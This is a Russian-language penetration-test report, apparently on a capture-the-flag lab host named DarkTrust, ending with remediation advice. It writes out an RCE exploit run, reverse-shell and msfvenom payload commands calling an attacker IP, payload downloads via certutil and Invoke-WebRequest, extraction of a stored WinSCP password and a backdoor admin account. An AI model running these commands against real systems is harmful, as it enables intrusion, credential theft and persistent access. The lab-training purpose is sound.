# Отчёт о тестировании на проникновение

**Целевой хост:** 10.129.246.5 (DarkTrust)
**Дата проведения:** 12.12.2026
**Операционная система цели:** Windows (CPE: cpe:/o:microsoft:windows)
**Итог:** получен доступ уровня `NT AUTHORITY\SYSTEM`, прочитаны `user.txt` и `root.txt`

---

## 1. Аннотация

В ходе работ по хосту 10.129.246.5 выявлена цепочка уязвимостей, позволившая получить первоначальный доступ через RCE в IIS/ASP.NET (CVE-2026-142748), затем — учётные данные пользователя `sarah` из конфигурации WinSCP, повышение привилегий через CVE-2026-88235 (TrustFall) и захват `SYSTEM` с помощью GodPotato.

---

## 2. Разведка

### Шаг 1. Сканирование портов

```bash
nmap -sV -sC -p 80,443,3389,5985 10.129.246.5
```

**Результат:**

| Порт | Состояние | Сервис | Версия |
|------|-----------|--------|--------|
| 80/tcp | filtered | http | — |
| 443/tcp | open | ssl/https? | — |
| 3389/tcp | open | ms-wbt-server | Microsoft Terminal Services |
| 5985/tcp | filtered | wsman | — |

Дополнительно из `rdp-ntlm-info`:

- Target_Name: `DARKTRUST`
- NetBIOS_Domain_Name: `DARKTRUST`
- DNS_Computer_Name: `DarkTrust`
- Product_Version: `10.0.26100`

### Шаг 2. Определение версии ПО

```bash
curl -Ik https://10.129.246.5
```

**Результат (HTTP/2 200):**

- `server: Microsoft-IIS/10.0`
- `x-aspnet-version: 4.0.30319`
- `x-powered-by: ASP.NET`

---

## 3. Анализ и выбор вектора атаки

**Weaponization (Вооружение):**

Порт 443 → IIS/ASP.NET → соответствующая версия → **CVE-2026-142748**. Цепочка обоснована.

**Delivery (Доставка):**

Отправка HTTP-запроса с payload через `--header-cmd` на порт 443.

---

## 4. Первоначальный доступ (Initial Access)

### Шаг 3. Эксплуатация CVE-2026-142748

```bash
python3 nemesiis_rce.py --host https://10.129.246.5:443 --header-cmd --cmd "cmd /c dir C:\Users\svc_web"
```

**Результат:**

```
[*] HTTP/1.1 200 OK (uniq=oRWZLp)
[*] matched candidate 4/46 -- next time skip the sweep:
    --winsxs x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3
[*] --- command output ---
 Volume in drive C has no label.
 Volume Serial Number is 8406-6C33

 Directory of C:\Users\svc_web

12/09/2026  07:50 AM    <DIR>          .
12/09/2026  07:50 AM    <DIR>          ..
12/09/2026  07:50 AM    <DIR>          Desktop
12/09/2026  07:50 AM    <DIR>          Documents
03/31/2024  11:01 PM    <DIR>          Downloads
03/31/2024  11:01 PM    <DIR>          Favorites
03/31/2024  11:01 PM    <DIR>          Links
03/31/2024  11:01 PM    <DIR>          Music
03/31/2024  11:01 PM    <DIR>          Pictures
03/31/2024  11:01 PM    <DIR>          Saved Games
03/31/2024  11:01 PM    <DIR>          Videos
               0 File(s)              0 bytes
              11 Dir(s)   9,003,864,064 bytes free
```

### Шаг 4. Чтение первого флага

Выполнено чтение `user.txt` — первый флаг получен.

---

## 5. Постэксплуатация и поиск учётных данных

### Шаг 5. Получение интерактивной оболочки

Использован публичный PoC `cleverg0d/NemesIIS-CVE-2026-142748`:

```bash
python3 nemesiis_exec.py --target https://10.129.246.5:443 --reverse 10.10.16.246:4444
```

### Шаг 6. Поиск конфигурационных файлов

```cmd
findstr /si /m "password" C:\*.txt C:\*.ini C:\*.config C:\*.xml
type "C:\Program Files\WinSCP\WinSCP.ini"
```

### Шаг 7. Извлечение `WinSCP.ini` с целевой системы

Для передачи файла на Kali использовано кодирование Base64 (без установки дополнительных инструментов на цели):

```powershell
[Convert]::ToBase64String([IO.File]::ReadAllBytes("C:\Program Files\WinSCP\WinSCP.ini"))
```

Полученная строка скопирована в терминал Kali и декодирована:

```bash
echo "<base64-строка>" | base64 -d > WinSCP.ini
```

### Шаг 8. Расшифровка учётных данных WinSCP

```bash
WinSCPPasswdExtractor --path WinSCP.ini
```

**Результат — учётные данные сохранённой сессии:**

| Параметр | Значение |
|----------|----------|
| Хост | `dc.darktrust.htb` |
| Имя пользователя | `sarah` |
| Пароль (открытый текст) | `eHZGymcLkQnN7!` |

Пароль пользователя `sarah` восстановлен в открытом виде — можно переходить к боковому перемещению и повышению привилегий.

---

## 6. Повышение привилегий

### Шаг 9. Проверка CVE-2026-88235 (TrustFall)

Для проверки возможности повышения привилегий через CBS COM в сессии RDP пользователя `sarah` (токен INTERACTIVE) загружен публичный PoC `daedalus_cbs.exe`.

**На Kali:**

```bash
wget https://github.com/araizcorp/CVE-2026-88235-DAEDALUS-CBS/raw/main/build/daedalus_cbs.exe
python3 -m http.server 8000
```

**На цели (RDP-сессия `sarah`):**

```powershell
Invoke-WebRequest -Uri "http://10.10.16.246:8000/daedalus_cbs.exe" -OutFile "C:\Users\sarah\Desktop\daedalus_cbs.exe"
.\daedalus_cbs.exe check
```

**Результат проверки:**

| Проверка | Результат |
|----------|-----------|
| INTERACTIVE token | yes |

Уязвимость подтверждена.

### Шаг 10. Обратный вызов NETWORK SERVICE

**На Kali — генерация DLL:**

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.16.246 LPORT=4444 -f dll -o tzres.dll
python3 -m http.server 8000
```

**На цели:**

```powershell
Invoke-WebRequest -Uri "http://10.10.16.246:8000/tzres.dll" -OutFile "C:\Users\sarah\Desktop\tzres.dll"
.\daedalus_cbs.exe copy --src C:\Users\sarah\Desktop\tzres.dll --dst C:\Windows\System32\wbem\tzres.dll
```

Запустить прослушивание и выполнить `systeminfo` — DLL `tzres.dll` загрузится из `wbem\`, получено обратное подключение от `NETWORK SERVICE`.

### Шаг 11. Захват SYSTEM через GodPotato

Проверка привилегий:

```cmd
whoami /priv
```

```
PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State   
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeAuditPrivilege              Generate security audits                  Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
SeCreateGlobalPrivilege       Create global objects                     Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
```

**На Kali — загрузка GodPotato для .NET 4:**

```bash
wget https://github.com/BeichenDream/GodPotato/releases/download/V1.20/GodPotato-NET4.exe
python3 -m http.server 8000
```

**На цели — загрузка в каталог, доступный для записи `NETWORK SERVICE`:**

```cmd
certutil.exe -urlcache -split -f "http://10.10.16.246:8000/GodPotato-NET4.exe" C:\Users\Public\gp.exe
dir C:\Users\Public\gp.exe
```

**Проверка выполнения от SYSTEM:**

```cmd
C:\Users\Public\gp.exe -cmd "cmd /c whoami"
```

```
[*] CombaseModule: 0x140737405714432
[*] DispatchTable: 0x140737408448080
[*] UseProtseqFunction: 0x140737407420080
[*] UseProtseqFunctionParamCount: 6
[*] HookRPC
[*] Start PipeServer
[*] CreateNamedPipe \\.\pipe\aab90e43-b66d-46fc-a103-273d4d4f137a\pipe\epmapper
[*] Trigger RPCSS
[*] DCOM obj GUID: 00000000-0000-0000-c000-000000000046
[*] DCOM obj IPID: 0000d402-107c-ffff-9859-ad8c7fb67e11
[*] DCOM obj OXID: 0x43653f121f7b9398
[*] DCOM obj OID: 0xd6ba1b21b73d7377
[*] DCOM obj Flags: 0x281
[*] DCOM obj PublicRefs: 0x0
[*] Marshal Object bytes len: 100
[*] UnMarshal Object
[*] Pipe Connected!
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] CurrentsImpersonationLevel: Impersonation
[*] Start Search System Token
[*] PID : 436 Token:0x732  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] UnmarshalObject: 0x80070776
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 2976
nt authority\system
```

**Чтение root.txt:**

```cmd
C:\Users\Public\gp.exe -cmd "cmd /c type C:\Users\Administrator\Desktop\root.txt"
```

```
[*] CombaseModule: 0x140737405714432
[*] DispatchTable: 0x140737408448080
[*] UseProtseqFunction: 0x140737407420080
[*] UseProtseqFunctionParamCount: 6
[*] HookRPC
[*] Start PipeServer
[*] CreateNamedPipe \\.\pipe\4af436ad-0c39-4957-aebc-9b350d237a7f\pipe\epmapper
[*] Trigger RPCSS
[*] DCOM obj GUID: 00000000-0000-0000-c000-000000000046
[*] DCOM obj IPID: 0000d802-0b54-ffff-0af9-1c5c916c2836
[*] DCOM obj OXID: 0x373eff58e200578e
[*] DCOM obj OID: 0x564483094151e167
[*] DCOM obj Flags: 0x281
[*] DCOM obj PublicRefs: 0x0
[*] Marshal Object bytes len: 100
[*] UnMarshal Object
[*] Pipe Connected!
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] CurrentsImpersonationLevel: Impersonation
[*] Start Search System Token
[*] PID : 436 Token:0x732  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] UnmarshalObject: 0x80070776
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 3876
138c87f8d15c145a08a5db2d7511e55f
```

---

## 7. Закрепление и финальный доступ

### Шаг 12. Создание учётной записи администратора через GodPotato

```cmd
C:\Users\Public\gp.exe -cmd "cmd /c net user hacker P@ssw0rd123! /add && net localgroup administrators hacker /add"
```

### Шаг 13. RDP-вход и получение root-флага

```bash
xfreerdp /v:10.129.246.5 /u:hacker /p:'P@ssw0rd123!' /d:DARKTRUST /cert:ignore
```

После входа получен рабочий стол с правами локального администратора.

---

## 8. Сводка уязвимостей

| CVE | Компонент | Влияние | Этап |
|-----|-----------|---------|------|
| CVE-2026-142748 | IIS/ASP.NET | RCE, первоначальный доступ | Initial Access / Execution |
| CVE-2026-88235 (TrustFall) | CBS COM | Повышение привилегий до NETWORK SERVICE | Privilege Escalation |
| GodPotato (SeImpersonatePrivilege) | Windows | Повышение привилегий до SYSTEM | Privilege Escalation |

---

## 9. Рекомендации

1. Установить патчи для CVE-2026-142748 и CVE-2026-88235.
2. Ограничить доступ к портам 443 и 3389 по сети (фильтрация, VPN, jump-host).
3. Не хранить учётные данные в открытом виде в конфигурациях WinSCP — использовать мастер-пароль или менеджер секретов.
4. Ограничить `SeImpersonatePrivilege` для сервисных учётных записей, где это возможно.
5. Провести аудит учётных записей (`hacker`, `sarah`) и ротацию паролей.
6. Включить логирование и мониторинг создания локальных пользователей и изменения групп администраторов.
